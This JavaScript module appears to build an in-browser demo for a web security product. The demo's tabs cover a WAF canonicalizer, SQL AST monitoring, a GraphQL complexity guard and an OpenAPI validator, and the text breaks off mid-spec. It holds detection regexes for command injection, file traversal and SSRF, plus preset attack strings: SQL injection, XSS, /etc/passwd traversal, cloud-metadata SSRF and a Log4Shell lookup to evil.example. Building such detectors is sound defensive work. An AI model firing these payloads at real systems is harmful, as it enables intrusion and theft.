// 100% Client-Side, $0 Zero-Server Interactive AegisOS v7.0 Browser Playground
// Runs completely inside the visitor's browser on static GitHub Pages — zero hosted APIs, zero cost.

export const PLAYGROUND_EXTRA_CSS = `
.pg-shell{display:grid;grid-template-columns:1fr;gap:20px}
.pg-panel{background:var(--panel);border:1px solid var(--border);border-radius:14px;padding:22px}
.pg-grid{display:grid;grid-template-columns:1.15fr .85fr;gap:18px;align-items:start}
@media(max-width:860px){.pg-grid{grid-template-columns:1fr}}
.pg-label{display:block;font-size:.76rem;text-transform:uppercase;letter-spacing:.06em;color:var(--muted);font-weight:700;margin:10px 0 6px}
.pg-input,.pg-textarea,.pg-select{width:100%;background:#030712;color:#e2e8f0;border:1px solid var(--border);border-radius:9px;padding:10px 12px;font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;font-size:.84rem;line-height:1.5}
.pg-input:focus,.pg-textarea:focus,.pg-select:focus{outline:none;border-color:var(--cyan)}
.pg-presets{display:flex;flex-wrap:wrap;gap:7px;margin:0 0 14px}
.pg-chip{padding:5px 10px;border-radius:999px;font-size:.76rem;font-weight:600;border:1px solid var(--border);background:#0f1933;color:#cbd5e1;cursor:pointer}
.pg-chip:hover{border-color:var(--cyan);color:#fff}
.pg-chip.benign{border-color:rgba(52,211,153,.35);color:#6ee7b7}
.pg-chip.attack{border-color:rgba(251,113,133,.35);color:#fda4af}
.pg-verdict{border-radius:12px;padding:16px;border:1px solid var(--border);background:#030712}
.pg-verdict.allow{border-color:rgba(52,211,153,.5);background:rgba(6,78,59,.18)}
.pg-verdict.block{border-color:rgba(251,113,133,.55);background:rgba(136,19,55,.22)}
.pg-badge{display:inline-flex;align-items:center;gap:6px;padding:4px 10px;border-radius:999px;font-size:.78rem;font-weight:800;letter-spacing:.05em}
.pg-badge.allow{background:rgba(52,211,153,.2);color:#6ee7b7}
.pg-badge.block{background:rgba(251,113,133,.22);color:#fda4af}
.pg-kv{display:grid;grid-template-columns:repeat(2,minmax(0,1fr));gap:10px;margin-top:12px}
.pg-metric{background:#090f1d;border:1px solid var(--border);border-radius:9px;padding:9px 11px}
.pg-metric .k{font-size:.68rem;text-transform:uppercase;color:var(--muted);letter-spacing:.05em}
.pg-metric .v{font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;font-size:.86rem;color:#f8fafc;margin-top:2px;word-break:break-word}
.pg-row{display:flex;gap:10px;flex-wrap:wrap;align-items:center}
`;

export const PLAYGROUND_HTML = `
<section class="hero" style="padding:44px 0 26px">
  <div class="container">
    <span class="pill">100% CLIENT-SIDE · $0 ZERO-SERVER · INSTANT IN-BROWSER EXECUTION</span>
    <h1>AegisOS v7.0 <span class="grad">Interactive Security Playground</span></h1>
    <p class="lead">
      Test AegisOS's multi-pass canonicalizer, linear-time OWASP rules, <strong>Learned SQL AST Baseline RASP</strong>,
      <strong>GraphQL AST Complexity Guard</strong>, and <strong>Positive-Security OpenAPI 3.x Validator</strong>
      directly in your browser — with zero external servers, zero logins, and sub-millisecond execution.
    </p>
  </div>
</section>

<section class="block" style="padding-top:24px">
  <div class="container pg-shell" data-tab-group>
    <div class="tabs" role="tablist">
      <button class="tab-btn active" data-tab="pg-waf" type="button">1. Edge WAF &amp; Canonicalizer</button>
      <button class="tab-btn" data-tab="pg-rasp" type="button">2. Learned SQL AST RASP</button>
      <button class="tab-btn" data-tab="pg-gql" type="button">3. GraphQL AST Guard</button>
      <button class="tab-btn" data-tab="pg-oas" type="button">4. OpenAPI 3.x Validator</button>
    </div>

    <!-- TAB 1: Edge WAF & Multi-Pass Canonicalizer -->
    <div class="tab-pane active pg-panel" data-pane="pg-waf">
      <h2 style="margin-bottom:6px">Multi-Pass Canonicalizer &amp; Linear-Time OWASP Inspector</h2>
      <p style="color:var(--muted);margin:0 0 14px;font-size:.9rem">Mirrors AegisOS's bounded 3-pass URL/HTML/Unicode/inline-comment canonicalizer and linear-time edge rules with 0% FP on apostrophes and SQL-word English.</p>
      <div class="pg-presets" id="waf-presets"></div>
      <div class="pg-grid">
        <div>
          <div class="pg-row">
            <div style="width:120px">
              <label class="pg-label" for="waf-method">Method</label>
              <select id="waf-method" class="pg-select">
                <option>GET</option><option>POST</option><option>PUT</option><option>PATCH</option><option>DELETE</option><option>FOOBAR</option>
              </select>
            </div>
            <div style="flex:1;min-width:200px">
              <label class="pg-label" for="waf-path">Path &amp; Query String</label>
              <input id="waf-path" class="pg-input" value="/api/v1/search?q=O'Brien" />
            </div>
          </div>
          <label class="pg-label" for="waf-body">Request Body Preview</label>
          <textarea id="waf-body" class="pg-textarea" rows="4">{"customer":"O'Brien","note":"Please select the best plan from the list"}</textarea>
          <label class="pg-label" for="waf-ua">User-Agent Header</label>
          <input id="waf-ua" class="pg-input" value="Mozilla/5.0 (compatible; AegisTester/7.0)" />
        </div>
        <div id="waf-out" class="pg-verdict allow"></div>
      </div>
    </div>

    <!-- TAB 2: Learned SQL AST Baseline RASP -->
    <div class="tab-pane pg-panel" data-pane="pg-rasp">
      <h2 style="margin-bottom:6px">Learned SQL AST Baseline RASP (Code-Sink Guard)</h2>
      <p style="color:var(--muted);margin:0 0 14px;font-size:.9rem">Exact client-side port of <code>extractSqlAstShape()</code> + <code>SqlAstBaseline</code> from <code>aegis-sdk-node</code>, <code>aegis-sdk-python</code>, and <code>aegis-sdk-java</code>. Literals normalize to <code>?</code> so parameterized queries pass with 0% FP while structural SQL injection drifts are caught immediately.</p>
      <div class="pg-presets" id="rasp-presets"></div>
      <div class="pg-grid">
        <div>
          <label class="pg-label" for="rasp-sql">Outbound SQL Statement at Database Sink</label>
          <textarea id="rasp-sql" class="pg-textarea" rows="4">SELECT id, email, plan FROM users WHERE last_name = 'O''Brien' AND active = 1</textarea>
          <div class="pg-row" style="margin-top:10px">
            <button id="rasp-learn-btn" class="btn" type="button">+ Learn Current Query as Benign Baseline</button>
            <button id="rasp-reset-btn" class="btn" type="button">Reset Default Baseline</button>
          </div>
          <div id="rasp-learned-list" style="margin-top:12px;font-size:.78rem;color:var(--muted)"></div>
        </div>
        <div id="rasp-out" class="pg-verdict allow"></div>
      </div>
    </div>

    <!-- TAB 3: GraphQL AST Depth / Alias / Complexity Guard -->
    <div class="tab-pane pg-panel" data-pane="pg-gql">
      <h2 style="margin-bottom:6px">Linear-Time GraphQL AST Depth, Alias &amp; Introspection Guard</h2>
      <p style="color:var(--muted);margin:0 0 14px;font-size:.9rem">Prevents recursive query DoS, alias amplification batch attacks, and unauthorized schema introspection without vulnerable regexes.</p>
      <div class="pg-presets" id="gql-presets"></div>
      <div class="pg-grid">
        <div>
          <div class="pg-row">
            <div style="width:120px"><label class="pg-label" for="gql-depth">Max Depth</label><input id="gql-depth" class="pg-input" type="number" value="6" min="1" max="20" /></div>
            <div style="width:120px"><label class="pg-label" for="gql-aliases">Max Aliases</label><input id="gql-aliases" class="pg-input" type="number" value="8" min="1" max="50" /></div>
            <div style="width:130px"><label class="pg-label" for="gql-fields">Max Fields</label><input id="gql-fields" class="pg-input" type="number" value="40" min="1" max="200" /></div>
            <label style="display:flex;align-items:center;gap:6px;margin-top:22px;font-size:.82rem;color:#cbd5e1;cursor:pointer">
              <input id="gql-intro" type="checkbox" checked /> Block Introspection
            </label>
          </div>
          <label class="pg-label" for="gql-query">GraphQL Document</label>
          <textarea id="gql-query" class="pg-textarea" rows="8">query GetProfile {
  user(id: 42) {
    id
    name
    orders {
      id
      total
    }
  }
}</textarea>
        </div>
        <div id="gql-out" class="pg-verdict allow"></div>
      </div>
    </div>

    <!-- TAB 4: Positive-Security OpenAPI 3.x Schema Validator -->
    <div class="tab-pane pg-panel" data-pane="pg-oas">
      <h2 style="margin-bottom:6px">Positive-Security OpenAPI 3.x Request &amp; Mass-Assignment Validator</h2>
      <p style="color:var(--muted);margin:0 0 14px;font-size:.9rem">Enforces strict contract compliance directly in <code>gateway-go</code> and Engine: catches shadow routes, disallowed methods, path parameter type violations, missing required fields, and mass-assignment privilege escalation.</p>
      <div class="pg-presets" id="oas-presets"></div>
      <div class="pg-grid">
        <div>
          <div class="pg-row">
            <div style="width:120px">
              <label class="pg-label" for="oas-method">Method</label>
              <select id="oas-method" class="pg-select">
                <option>POST</option><option>GET</option><option>PUT</option><option>DELETE</option>
              </select>
            </div>
            <div style="flex:1;min-width:200px">
              <label class="pg-label" for="oas-path">Request Path</label>
              <input id="oas-path" class="pg-input" value="/api/v1/users" />
            </div>
          </div>
          <label class="pg-label" for="oas-body">JSON Request Body</label>
          <textarea id="oas-body" class="pg-textarea" rows="3">{"email":"dev@example.com","name":"Ada Lovelace"}</textarea>
          <label class="pg-label" for="oas-spec">OpenAPI 3.0 Spec (Editable JSON)</label>
          <textarea id="oas-spec" class="pg-textarea" rows="8"></textarea>
        </div>
        <div id="oas-out" class="pg-verdict allow"></div>
      </div>
    </div>
  </div>
</section>
`;

export const PLAYGROUND_CLIENT_JS = `
(function(){
  if (!document.getElementById('waf-out')) return;
  const esc = (s) => String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;');

  // ========= 1. MULTI-PASS CANONICALIZER + LINEAR-TIME EDGE WAF =========
  const ALLOWED_METHODS = new Set(['GET','POST','PUT','PATCH','DELETE','HEAD','OPTIONS']);
  function canonicalize(input) {
    let cur = String(input || '');
    let passes = 0;
    for (let i = 0; i < 3; i++) {
      if (!cur.includes('%') && !cur.includes('+')) break;
      try {
        const dec = decodeURIComponent(cur.replace(/\\+/g, ' '));
        if (dec === cur) break;
        cur = dec;
        passes++;
      } catch { break; }
    }
    if (cur.includes('&')) {
      const decHtml = cur
        .replace(/&#x([0-9a-fA-F]{1,6});?/g, (_, h) => String.fromCodePoint(parseInt(h, 16) || 32))
        .replace(/&#([0-9]{1,7});?/g, (_, d) => String.fromCodePoint(parseInt(d, 10) || 32))
        .replace(/&lt;/gi, '<').replace(/&gt;/gi, '>').replace(/&quot;/gi, '"').replace(/&apos;/gi, "'");
      if (decHtml !== cur) { cur = decHtml; passes++; }
    }
    if (cur.includes('\\\\u') || cur.includes('\\\\x')) {
      const decEsc = cur
        .replace(/\\\\u([0-9a-fA-F]{4})/g, (_, h) => String.fromCharCode(parseInt(h, 16)))
        .replace(/\\\\x([0-9a-fA-F]{2})/g, (_, h) => String.fromCharCode(parseInt(h, 16)));
      if (decEsc !== cur) { cur = decEsc; passes++; }
    }
    cur = cur.replace(/\\x00/g, '');
    const spaced = cur.replace(/\\/\\*[^*]{0,200}\\*\\//g, ' ');
    const collapsed = cur.replace(/\\/\\*[^*]{0,200}\\*\\//g, '');
    const rawLen = Math.max(1, input.length);
    const delta = Math.min(1, Math.abs(input.length - spaced.length) / rawLen + 0.12 * Math.min(passes, 4));
    return { spaced, collapsed, passes, delta: Number(delta.toFixed(3)) };
  }

  const WAF_RULES = [
    { id: 'builtin-sqli-union', name: 'SQL Injection (UNION SELECT)', re: /\\bunion\\s+(?:all\\s+|distinct\\s+)?select\\b/i },
    { id: 'builtin-sqli-tautology', name: 'SQL Injection (Boolean Tautology)', re: /(?:'|"|\\))\\s*(?:or|and)\\s+(?:'?\\d|true\\b|'[^']{1,12}'\\s*=)/i },
    { id: 'builtin-sqli-stacked', name: 'SQL Injection (Stacked / Time-Blind)', re: /;\\s*(?:drop|truncate|alter|delete\\s+from|insert\\s+into)\\b|\\b(?:sleep|pg_sleep|benchmark|waitfor\\s+delay)\\s*\\(?/i },
    { id: 'builtin-xss-tag', name: 'Cross-Site Scripting (HTML/Event/URI)', re: /<\\s*(?:script|iframe|object|embed|svg|img|body|details)\\b|(?:^|[\\s/'"<>])on[a-z]{3,20}\\s*=|(?:javascript|vbscript)\\s*:/i },
    { id: 'builtin-lfi-traversal', name: 'Path Traversal / LFI', re: /(?:\\.\\.\\/|\\.\\.\\\\){2}|\\/etc\\/(?:passwd|shadow|hosts)|\\/proc\\/self\\/|\\.env\\b|\\.git\\/config/i },
    { id: 'builtin-cmdi-shell', name: 'OS Command Injection', re: /\\$\\(\\s*(?:whoami|id|cat|sh|bash|curl|wget|uname)\\b|(?:;|\\|\\||&&|\\|)\\s*(?:cat|id|whoami|uname|curl|wget|bash|sh|powershell)\\b/i },
    { id: 'builtin-ssrf-meta', name: 'SSRF Cloud Metadata / Loopback', re: /169\\.254\\.169\\.254|metadata\\.google\\.internal|::ffff:169\\.254\\.169\\.254/i },
    { id: 'builtin-log4shell', name: 'JNDI / Log4Shell Injection', re: /\\$\\{\\s*jndi\\s*:/i },
    { id: 'builtin-proto-pollution', name: 'Prototype Pollution', re: /__proto__|constructor\\.prototype/i },
    { id: 'builtin-xxe', name: 'XML External Entity (XXE)', re: /<!\\s*(?:doctype|entity)\\b[^>]*(?:system|public)/i },
    { id: 'builtin-nosqli', name: 'NoSQL Operator Injection', re: /["']?\\$(?:where|ne|gt|gte|lt|lte|regex|expr)["']?\\s*[:=]/i },
    { id: 'builtin-ssti', name: 'Server-Side Template Injection', re: /\\{\\{\\s*(?:config|self|request|\\d+\\s*[*+\\-/]\\s*\\d+)/i },
  ];
  const SCANNER_UA = /sqlmap|nikto|acunetix|nessus|masscan|hydra|nuclei|wfuzz|gobuster|ffuf/i;

  function runWaf() {
    const t0 = performance.now();
    const method = document.getElementById('waf-method').value;
    const rawPath = document.getElementById('waf-path').value;
    const rawBody = document.getElementById('waf-body').value;
    const ua = document.getElementById('waf-ua').value;
    const combined = rawPath + ' ' + rawBody;
    const c = canonicalize(combined);

    let hit = null;
    if (!ALLOWED_METHODS.has(method)) {
      hit = { id: 'edge-method-hygiene', name: 'Disallowed Non-Standard HTTP Method (' + method + ')' };
    } else if (SCANNER_UA.test(ua)) {
      hit = { id: 'builtin-scanner-ua', name: 'Automated Attack Scanner User-Agent' };
    } else {
      for (const cand of [c.spaced, c.collapsed, combined]) {
        for (const r of WAF_RULES) {
          if (r.re.test(cand)) { hit = r; break; }
        }
        if (hit) break;
      }
    }
    const elapsed = (performance.now() - t0).toFixed(2);
    const out = document.getElementById('waf-out');
    out.className = 'pg-verdict ' + (hit ? 'block' : 'allow');
    out.innerHTML =
      '<div class="pg-row" style="justify-content:space-between">' +
        '<span class="pg-badge ' + (hit ? 'block' : 'allow') + '">' + (hit ? 'BLOCKED / HONEYPOT' : 'ALLOW (CLEAN)') + '</span>' +
        '<span style="font-family:monospace;font-size:.8rem;color:var(--muted)">' + elapsed + ' ms in-browser</span>' +
      '</div>' +
      '<div class="pg-kv">' +
        '<div class="pg-metric"><div class="k">Matched Rule</div><div class="v">' + esc(hit ? hit.id : 'none') + '</div></div>' +
        '<div class="pg-metric"><div class="k">Classification</div><div class="v">' + esc(hit ? hit.name : 'Benign HTTP traffic (0% FP)') + '</div></div>' +
        '<div class="pg-metric"><div class="k">Decoding Passes</div><div class="v">' + c.passes + ' pass(es) · delta ' + c.delta + '</div></div>' +
        '<div class="pg-metric"><div class="k">Engine Action</div><div class="v">' + (hit ? '403 / Shadow Honeypot + PL2 Escalation' : 'Fast-Path Forward (<0.3 ms)') + '</div></div>' +
      '</div>' +
      '<div class="pg-metric" style="margin-top:10px"><div class="k">Canonicalized Payload (Post-Decode)</div><div class="v">' + esc(c.spaced.slice(0, 240)) + '</div></div>';
  }

  const WAF_PRESETS = [
    { kind: 'benign', label: "Benign: O'Brien + SQL English", method: 'POST', path: "/api/v1/search?q=O'Brien", body: '{"customer":"O\\'Brien","note":"Please select the best plan from the list"}', ua: 'Mozilla/5.0' },
    { kind: 'benign', label: 'Benign: JWT & Nested JSON', method: 'POST', path: '/api/v1/orders', body: '{"items":[{"sku":"BK-101","qty":2}],"currency":"USD"}', ua: 'Mozilla/5.0' },
    { kind: 'attack', label: 'Attack: Double-Encoded SQLi', method: 'GET', path: '/api/v1/users?id=1%2527%2520OR%25201%253D1--', body: '', ua: 'Mozilla/5.0' },
    { kind: 'attack', label: 'Attack: UN/**/ION Comment Split', method: 'GET', path: "/api/v1/items?id=1' UN/**/ION SEL/**/ECT password FROM users--", body: '', ua: 'Mozilla/5.0' },
    { kind: 'attack', label: 'Attack: HTML-Encoded XSS', method: 'POST', path: '/api/v1/comments', body: '{"text":"&#x3c;svg onload=alert(1)&#x3e;"}', ua: 'Mozilla/5.0' },
    { kind: 'attack', label: 'Attack: LFI /etc/passwd', method: 'GET', path: '/files/%252e%252e/%252e%252e/etc/passwd', body: '', ua: 'Mozilla/5.0' },
    { kind: 'attack', label: 'Attack: AWS SSRF Metadata', method: 'POST', path: '/api/v1/webhook', body: '{"url":"http://169.254.169.254/latest/meta-data/"}', ua: 'Mozilla/5.0' },
    { kind: 'attack', label: 'Attack: Log4Shell JNDI', method: 'POST', path: '/api/v1/login', body: '{"user":"\${jndi:ldap://evil.example/a}"}', ua: 'Mozilla/5.0' },
  ];
  const wafPresetBox = document.getElementById('waf-presets');
  WAF_PRESETS.forEach((p) => {
    const b = document.createElement('button');
    b.type = 'button';
    b.className = 'pg-chip ' + p.kind;
    b.textContent = p.label;
    b.addEventListener('click', () => {
      document.getElementById('waf-method').value = p.method;
      document.getElementById('waf-path').value = p.path;
      document.getElementById('waf-body').value = p.body;
      document.getElementById('waf-ua').value = p.ua;
      runWaf();
    });
    wafPresetBox.appendChild(b);
  });
  ['waf-method','waf-path','waf-body','waf-ua'].forEach((id) => {
    document.getElementById(id).addEventListener('input', runWaf);
    document.getElementById(id).addEventListener('change', runWaf);
  });
  runWaf();

  // ========= 2. LEARNED SQL AST BASELINE RASP =========
  const SQL_KW = new Set(['SELECT','FROM','WHERE','AND','OR','NOT','IN','IS','NULL','LIKE','BETWEEN','JOIN','INNER','LEFT','RIGHT','OUTER','ON','GROUP','BY','HAVING','ORDER','LIMIT','OFFSET','INSERT','INTO','VALUES','UPDATE','SET','DELETE','CREATE','ALTER','DROP','TRUNCATE','TABLE','UNION','ALL','DISTINCT','AS','CASE','WHEN','THEN','ELSE','END','EXISTS','EXEC','EXECUTE','SLEEP','PG_SLEEP','BENCHMARK','WAITFOR','DELAY','INFORMATION_SCHEMA','PG_CATALOG','SQLITE_MASTER','TRUE','FALSE']);
  function extractSqlAstShape(sql) {
    const s = String(sql || '');
    const tokens = [];
    let i = 0, statements = 1, hasComment = false, hasUnion = false, tautology = false;
    while (i < s.length) {
      const ch = s[i];
      if (/\\s/.test(ch)) { i++; continue; }
      if (ch === '-' && s[i+1] === '-') { hasComment = true; tokens.push('CMT'); break; }
      if (ch === '/' && s[i+1] === '*') {
        hasComment = true; tokens.push('CMT');
        const end = s.indexOf('*/', i+2);
        i = end >= 0 ? end + 2 : s.length;
        continue;
      }
      if (ch === ';') {
        tokens.push(';');
        if (s.slice(i+1).trim().length > 0) statements++;
        i++; continue;
      }
      if (ch === "'" || ch === '"') {
        const q = ch; i++;
        while (i < s.length) {
          if (s[i] === q && s[i+1] === q) { i += 2; continue; }
          if (s[i] === '\\\\' && i+1 < s.length) { i += 2; continue; }
          if (s[i] === q) { i++; break; }
          i++;
        }
        tokens.push('?'); continue;
      }
      if (ch === '$' && /[0-9]/.test(s[i+1] || '')) {
        i++; while (i < s.length && /[0-9]/.test(s[i])) i++;
        tokens.push('?'); continue;
      }
      if (/[0-9]/.test(ch)) {
        while (i < s.length && /[0-9.]/.test(s[i])) i++;
        tokens.push('?'); continue;
      }
      if (/[a-zA-Z_]/.test(ch)) {
        let j = i;
        while (j < s.length && /[a-zA-Z0-9_.$]/.test(s[j])) j++;
        const word = s.slice(i, j).toUpperCase();
        if (word === 'UNION') hasUnion = true;
        tokens.push(SQL_KW.has(word) ? word : 'ID');
        i = j; continue;
      }
      if ((ch === '=' || ch === '!' || ch === '<' || ch === '>') && s[i+1] === '=') {
        tokens.push(ch + '='); i += 2; continue;
      }
      tokens.push(ch); i++;
    }
    const shape = tokens.join(' ');
    if (/\\bOR\\s+(?:\\?\\s*=\\s*\\?|TRUE)\\b/.test(shape)) tautology = true;
    const op = tokens[0] || 'UNKNOWN';
    let table = 'ID';
    const fromIdx = tokens.indexOf('FROM');
    const intoIdx = tokens.indexOf('INTO');
    if (fromIdx >= 0 && tokens[fromIdx+1]) table = tokens[fromIdx+1];
    else if (intoIdx >= 0 && tokens[intoIdx+1]) table = tokens[intoIdx+1];
    return { shape, bucket: op + ':' + table, statements, hasComment, hasUnion, tautology, tokenCount: tokens.length };
  }

  const DEFAULT_BASELINE_SQL = [
    "SELECT id, email, plan FROM users WHERE last_name = 'Smith' AND active = 1",
    "SELECT id, total, status FROM orders WHERE user_id = $1 ORDER BY id DESC LIMIT 20",
    "INSERT INTO users (email, name) VALUES ($1, $2)",
    "UPDATE orders SET status = $1 WHERE id = $2",
  ];
  let learnedShapes = new Set(DEFAULT_BASELINE_SQL.map((q) => extractSqlAstShape(q).shape));

  function renderLearnedList() {
    document.getElementById('rasp-learned-list').innerHTML =
      '<strong>Learned Benign AST Shapes (' + learnedShapes.size + '):</strong><br/>' +
      Array.from(learnedShapes).map((sh) => '<code style="display:block;margin-top:4px;color:#94a3b8">' + esc(sh) + '</code>').join('');
  }

  function runRasp() {
    const t0 = performance.now();
    const sql = document.getElementById('rasp-sql').value;
    const ast = extractSqlAstShape(sql);
    let anomaly = null;
    if (ast.statements > 1) anomaly = { type: 'sql_stacked_query', reason: 'Multi-statement stacked SQL execution (' + ast.statements + ' statements)' };
    else if (ast.tautology) anomaly = { type: 'sql_boolean_tautology', reason: 'Injected boolean tautology (OR ? = ? / OR TRUE) detected in AST' };
    else if (ast.hasUnion && !learnedShapes.has(ast.shape)) anomaly = { type: 'sql_ast_drift', reason: 'Unseen UNION set-operation drifted from learned benign SQL AST baseline' };
    else if (ast.hasComment && !learnedShapes.has(ast.shape)) anomaly = { type: 'sql_comment_truncation', reason: 'Unseen SQL comment truncation token (CMT) outside baseline' };
    else if (!learnedShapes.has(ast.shape)) anomaly = { type: 'sql_ast_drift', reason: 'Query AST shape not in learned allowlist — alerts in monitor mode or blocks in enforce mode' };
    const elapsed = (performance.now() - t0).toFixed(2);
    const out = document.getElementById('rasp-out');
    out.className = 'pg-verdict ' + (anomaly ? 'block' : 'allow');
    out.innerHTML =
      '<div class="pg-row" style="justify-content:space-between">' +
        '<span class="pg-badge ' + (anomaly ? 'block' : 'allow') + '">' + (anomaly ? 'BLOCKED (' + esc(anomaly.type) + ')' : 'ALLOW (AST MATCH)') + '</span>' +
        '<span style="font-family:monospace;font-size:.8rem;color:var(--muted)">' + elapsed + ' ms</span>' +
      '</div>' +
      '<div class="pg-kv">' +
        '<div class="pg-metric"><div class="k">Baseline Status</div><div class="v">' + (learnedShapes.has(ast.shape) ? 'Verified Benign Shape' : 'Unseen Structural Drift') + '</div></div>' +
        '<div class="pg-metric"><div class="k">Statements / Tokens</div><div class="v">' + ast.statements + ' stmt · ' + ast.tokenCount + ' tokens</div></div>' +
      '</div>' +
      '<div class="pg-metric" style="margin-top:10px"><div class="k">Extracted Structural AST Shape</div><div class="v">' + esc(ast.shape || '(empty)') + '</div></div>' +
      '<div class="pg-metric" style="margin-top:10px"><div class="k">RASP Sink Evaluation</div><div class="v">' + esc(anomaly ? anomaly.reason : 'Exact structural AST match — 0% FP on parameterized literals & apostrophes') + '</div></div>';
    renderLearnedList();
  }

  const RASP_PRESETS = [
    { kind: 'benign', label: "Benign: Parameterized O'Brien", sql: "SELECT id, email, plan FROM users WHERE last_name = 'O''Brien' AND active = 1" },
    { kind: 'benign', label: 'Benign: Parameterized Orders ($1)', sql: 'SELECT id, total, status FROM orders WHERE user_id = $1 ORDER BY id DESC LIMIT 20' },
    { kind: 'attack', label: 'Attack: Boolean Tautology OR 1=1', sql: "SELECT id, email, plan FROM users WHERE last_name = '' OR 1=1 --" },
    { kind: 'attack', label: 'Attack: UNION Password Dump', sql: "SELECT id, email, plan FROM users WHERE last_name = 'x' UNION SELECT 1, password_hash, 'admin' FROM credentials" },
    { kind: 'attack', label: 'Attack: Stacked DROP TABLE', sql: "UPDATE orders SET status = 'paid' WHERE id = 1; DROP TABLE audit_logs" },
  ];
  const raspPresetBox = document.getElementById('rasp-presets');
  RASP_PRESETS.forEach((p) => {
    const b = document.createElement('button');
    b.type = 'button';
    b.className = 'pg-chip ' + p.kind;
    b.textContent = p.label;
    b.addEventListener('click', () => { document.getElementById('rasp-sql').value = p.sql; runRasp(); });
    raspPresetBox.appendChild(b);
  });
  document.getElementById('rasp-sql').addEventListener('input', runRasp);
  document.getElementById('rasp-learn-btn').addEventListener('click', () => {
    const sh = extractSqlAstShape(document.getElementById('rasp-sql').value).shape;
    if (sh) learnedShapes.add(sh);
    runRasp();
  });
  document.getElementById('rasp-reset-btn').addEventListener('click', () => {
    learnedShapes = new Set(DEFAULT_BASELINE_SQL.map((q) => extractSqlAstShape(q).shape));
    runRasp();
  });
  runRasp();

  // ========= 3. LINEAR-TIME GRAPHQL AST GUARD =========
  function analyzeGraphQL(src, maxDepth, maxAliases, maxFields, blockIntro) {
    let i = 0, depth = 0, maxD = 0, aliases = 0, fields = 0, introspection = false, inArgs = 0;
    const s = String(src || '');
    while (i < s.length) {
      const ch = s[i];
      if (ch === '#') { while (i < s.length && s[i] !== '\\n') i++; continue; }
      if (ch === '"') {
        i++; while (i < s.length) { if (s[i] === '\\\\') { i += 2; continue; } if (s[i] === '"') { i++; break; } i++; }
        continue;
      }
      if (ch === '(') { inArgs++; i++; continue; }
      if (ch === ')') { inArgs = Math.max(0, inArgs - 1); i++; continue; }
      if (ch === '{') { depth++; if (depth > maxD) maxD = depth; i++; continue; }
      if (ch === '}') { depth = Math.max(0, depth - 1); i++; continue; }
      if (/[a-zA-Z_]/.test(ch)) {
        let j = i;
        while (j < s.length && /[a-zA-Z0-9_]/.test(s[j])) j++;
        const ident = s.slice(i, j);
        let k = j; while (k < s.length && /\\s/.test(s[k])) k++;
        if (ident === '__schema' || ident === '__type') introspection = true;
        if (depth > 0 && inArgs === 0) {
          if (s[k] === ':') { aliases++; }
          else if (ident !== 'on' && ident !== 'fragment' && ident !== 'query' && ident !== 'mutation') { fields++; }
        }
        i = j; continue;
      }
      i++;
    }
    const reasons = [];
    if (maxD > maxDepth) reasons.push('Query depth ' + maxD + ' exceeds maxDepth (' + maxDepth + ')');
    if (aliases > maxAliases) reasons.push('Alias count ' + aliases + ' exceeds maxAliases (' + maxAliases + ')');
    if (fields > maxFields) reasons.push('Selection fields ' + fields + ' exceeds maxFields (' + maxFields + ')');
    if (blockIntro && introspection) reasons.push('Schema introspection (__schema / __type) blocked by policy');
    return { depth: maxD, aliases, fields, introspection, blocked: reasons.length > 0, reasons };
  }

  function runGql() {
    const t0 = performance.now();
    const res = analyzeGraphQL(
      document.getElementById('gql-query').value,
      Number(document.getElementById('gql-depth').value) || 6,
      Number(document.getElementById('gql-aliases').value) || 8,
      Number(document.getElementById('gql-fields').value) || 40,
      document.getElementById('gql-intro').checked
    );
    const elapsed = (performance.now() - t0).toFixed(2);
    const out = document.getElementById('gql-out');
    out.className = 'pg-verdict ' + (res.blocked ? 'block' : 'allow');
    out.innerHTML =
      '<div class="pg-row" style="justify-content:space-between">' +
        '<span class="pg-badge ' + (res.blocked ? 'block' : 'allow') + '">' + (res.blocked ? 'BLOCKED (GRAPHQL POLICY)' : 'ALLOW (WITHIN BUDGET)') + '</span>' +
        '<span style="font-family:monospace;font-size:.8rem;color:var(--muted)">' + elapsed + ' ms</span>' +
      '</div>' +
      '<div class="pg-kv">' +
        '<div class="pg-metric"><div class="k">Nesting Depth</div><div class="v">' + res.depth + '</div></div>' +
        '<div class="pg-metric"><div class="k">Aliases</div><div class="v">' + res.aliases + '</div></div>' +
        '<div class="pg-metric"><div class="k">Selection Fields</div><div class="v">' + res.fields + '</div></div>' +
        '<div class="pg-metric"><div class="k">Introspection</div><div class="v">' + (res.introspection ? 'DETECTED' : 'No') + '</div></div>' +
      '</div>' +
      '<div class="pg-metric" style="margin-top:10px"><div class="k">Policy Verdict</div><div class="v">' + esc(res.blocked ? res.reasons.join(' · ') : 'Valid GraphQL operation within configured AST complexity bounds') + '</div></div>';
  }

  const GQL_PRESETS = [
    { kind: 'benign', label: 'Benign: User + Orders', q: 'query GetProfile {\\n  user(id: 42) {\\n    id\\n    name\\n    orders {\\n      id\\n      total\\n    }\\n  }\\n}' },
    { kind: 'attack', label: 'Attack: Depth=9 DoS', q: 'query Deep { a { b { c { d { e { f { g { h { id } } } } } } } } }' },
    { kind: 'attack', label: 'Attack: 12-Alias Batch Abuse', q: 'mutation Brute {\\n  a1: login(u:"a") { ok } a2: login(u:"b") { ok } a3: login(u:"c") { ok }\\n  a4: login(u:"d") { ok } a5: login(u:"e") { ok } a6: login(u:"f") { ok }\\n  a7: login(u:"g") { ok } a8: login(u:"h") { ok } a9: login(u:"i") { ok }\\n  a10: login(u:"j") { ok } a11: login(u:"k") { ok } a12: login(u:"l") { ok }\\n}' },
    { kind: 'attack', label: 'Attack: __schema Introspection', q: 'query { __schema { types { name fields { name } } } }' },
  ];
  const gqlPresetBox = document.getElementById('gql-presets');
  GQL_PRESETS.forEach((p) => {
    const b = document.createElement('button');
    b.type = 'button';
    b.className = 'pg-chip ' + p.kind;
    b.textContent = p.label;
    b.addEventListener('click', () => { document.getElementById('gql-query').value = p.q; runGql(); });
    gqlPresetBox.appendChild(b);
  });
  ['gql-query','gql-depth','gql-aliases','gql-fields','gql-intro'].forEach((id) => {
    document.getElementById(id).addEventListener('input', runGql);
    document.getElementById(id).addEventListener('change', runGql);
  });
  runGql();

  // ========= 4. POSITIVE-SECURITY OPENAPI 3.X VALIDATOR =========
  const DEFAULT_OAS = {
    openapi: '3.0.3',
    info: { title: 'Payments & Users API', version: '1.0.0' },
    paths: {
      '/api/v1/users': {
        post: {
          requestBody: {
            required: true,
            content: {
              'application/json': {
                schema: {
                  type: 'object',
